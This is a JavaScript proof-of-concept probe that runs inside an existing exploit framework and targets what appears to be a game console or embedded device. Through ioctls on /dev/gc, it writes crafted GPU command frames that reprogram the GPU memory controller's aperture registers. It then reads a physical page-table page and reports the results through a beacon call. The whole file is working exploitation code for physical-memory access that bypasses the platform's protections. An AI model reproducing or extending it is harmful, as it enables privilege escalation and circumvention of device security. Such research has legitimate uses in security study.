// probe318 — program the GMC system aperture and test identity mapping.
// Kernel init (FUN_80bf7c40) programs 0x2985/0x2986 transiently as [0,0x22000]
// (4 KiB units -> 544 MiB) and finally as [1,0] (disabled). We program a small
// window [0, 0x70000] (<= 1.75 GiB with 4 KiB units) so the ring at
// 0xf800044000 (~1 TiB) stays outside and the engine keeps working.
// Then TC-read PA 0x64de0004 (vmid0 PT page, known from register 0x28eb).
// A page table entry's high dword there is 0x00400000 (fill 0x40000000000000).
//   pt0=0x00400000 -> aperture is identity: GPU VA == PA, physical read works
//   pt=0xff00000   -> reads unaffected (window semantics differ)
//   async crash    -> low VAs are not identity-mapped by this window
globalThis.POC_ROUNDS = 5;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let loSet = -2, hiSet = -2, cl1 = -2, cl2 = -2;
let vLo = 0, vHi = 0, frA = -2, frB = -2, ptA = 0, ptB = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function setframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0xc0016800);
  write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value);
  write32(F + 0x10, 0xc0031000);
  write32(F + 0x1c, 0x00000000);
}
function copyframe(src, ctrl) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, ctrl || 0);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    setframe(0x2985, 0x00000000); // LOW = 0
    const c1 = [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'setLo' },
                { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close1' }];
    setframe(0x2986, 0x00070000); // HIGH = 0x70000
    c1.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'setHi' });
    c1.push({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close2' });
    c1.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c1;
  }
  if (R === 2) {
    copyframe(0x2985);
    const c2 = [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyLo' },
                { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readLo' },
                { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close3' }];
    copyframe(0x2986);
    c2.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyHi' });
    c2.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readHi' });
    c2.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c2;
  }
  if (R === 3) {
    copyframe(0x64de0004, 0x00100002); // TC read of the PT page +4
    return [
      { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'tcA' },
      { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readA' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  copyframe(0x64de0000, 0x00100002); // TC read of the PT page base
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'tcB' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readB' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) {
    loSet = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    cl1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
    hiSet = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
    cl2 = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
    return false;
  }
  if (R === 2) {
    vLo = Number((u64(ro) >> 8n) & 0xffffffffn);
    vHi = Number((u64(ro) >> 8n) & 0xffffffffn);
    return false;
  }
  if (R === 3) { frA = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); ptA = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  frB = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  ptB = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P318', `fd=${fd}|setLo=${loSet}|setHi=${hiSet}|vLo=${h(vLo)}|vHi=${h(vHi)}|tcA=${frA}/${h(ptA)}|tcB=${frB}/${h(ptB)}|e${e}`);
}
